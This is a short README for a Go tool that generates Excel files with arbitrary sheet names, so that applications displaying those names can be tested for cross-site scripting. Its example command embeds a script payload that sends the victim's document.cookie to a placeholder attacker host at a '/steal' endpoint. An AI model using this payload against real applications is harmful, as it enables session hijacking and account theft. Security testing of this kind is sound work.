# XLSX Payload Sheet Name Generator

A small Go tool that creates .xlsx files with fully custom sheet names — including payloads.
It is intended for security testing and proof-of-concepts of XSS vulnerabilities in applications that process Excel sheet names.
Unlike common spreadsheet editors, this generator does not impose character or length restrictions on sheet names, making it easier to craft edge-case test files.

## Usage 

### Flags

* -`payload` (string): Defines the payload or string to use as one of the sheet names.

    **Default**: ```javascript '><script>alert(1)</script> ```


### Example

```bash
go run generate.go -payload "'><script>fetch('http://<IP>:8080/steal?cookie='+document.cookie)</script>"
```